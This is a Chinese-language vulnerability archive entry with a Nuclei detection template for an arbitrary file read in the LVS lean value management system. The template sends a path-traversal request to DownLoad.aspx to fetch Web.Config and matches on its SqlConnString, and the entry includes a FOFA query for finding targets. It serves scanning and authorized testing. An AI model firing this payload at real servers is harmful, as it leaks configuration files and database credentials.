---
title: 'lvs-download-lfi: LVS DownLoad.aspx - Local File Inclusion (LFI)'
cve: ''
severity: 高危
type: ''
vendor: ''
product: lvs
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/lvs-download-lfi.yaml
biupoc_url: https://poc.biu.life/ti/_30TQMM39WbwC7g6P4IWWhbhHNNzOwPOTrW_7WoVx1SrYRxYBg9QVeAcpaizXQPF6ZItmgg7NYC3d8xb94jLe2K35TblqsoROETO3KcSKvLwZEd-Yw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/lvs-download-lfi.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.2
- https://github.com/projectdiscovery/nuclei-templates/releases
---

# lvs-download-lfi: LVS DownLoad.aspx - Local File Inclusion (LFI)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_30TQMM39WbwC7g6P4IWWhbhHNNzOwPOTrW_7WoVx1SrYRxYBg9QVeAcpaizXQPF6ZItmgg7NYC3d8xb94jLe2K35TblqsoROETO3KcSKvLwZEd-Yw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：lvs
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

LVS lean value management system DownLoad.aspx has an arbitrary file reading vulnerability.

## PoC

```yaml
id: lvs-download-lfi

info:
  name: LVS DownLoad.aspx - Local File Inclusion (LFI)
  author: pussycat0x
  severity: high
  description: |
    LVS lean value management system DownLoad.aspx has an arbitrary file reading vulnerability.
  reference:
    - https://github.com/wy876/POC/blob/main/LVS%E7%B2%BE%E7%9B%8A%E4%BB%B7%E5%80%BC%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FDownLoad.aspx%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md#lvs%E7%B2%BE%E7%9B%8A%E4%BB%B7%E5%80%BC%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9Fdownloadaspx%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E
  metadata:
    verified: true
    max-request: 1
    fofa-query: body="/ajax/LVS.Core.Common.STSResult,LVS.Core.Common.ashx"
  tags: lvs,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/Business/DownLoad.aspx?p=UploadFile/../Web.Config"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '<configuration>'
          - '<appSettings>'
          - '<add key="SqlConnString"'
        condition: and

      - type: word
        part: content_type
        words:
          - 'application/ms-excel'

      - type: status
        status:
          - 200
# digest: 4a0a0047304502205a4c63a2265cca26088f0ff88b2c6564bb2286a85f0665e9f64432670d3480aa022100e79741e6c818b13b90eb3db868bbbe0e7de569555d8d39111814566b8a1373a0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_lvs-download-lfi-lvs-download-aspx-local-file-inclusion-lfi.yaml`](../../pocs/2025/2025_lvs-download-lfi-lvs-download-aspx-local-file-inclusion-lfi.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/lvs-download-lfi.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.2
- https://github.com/projectdiscovery/nuclei-templates/releases
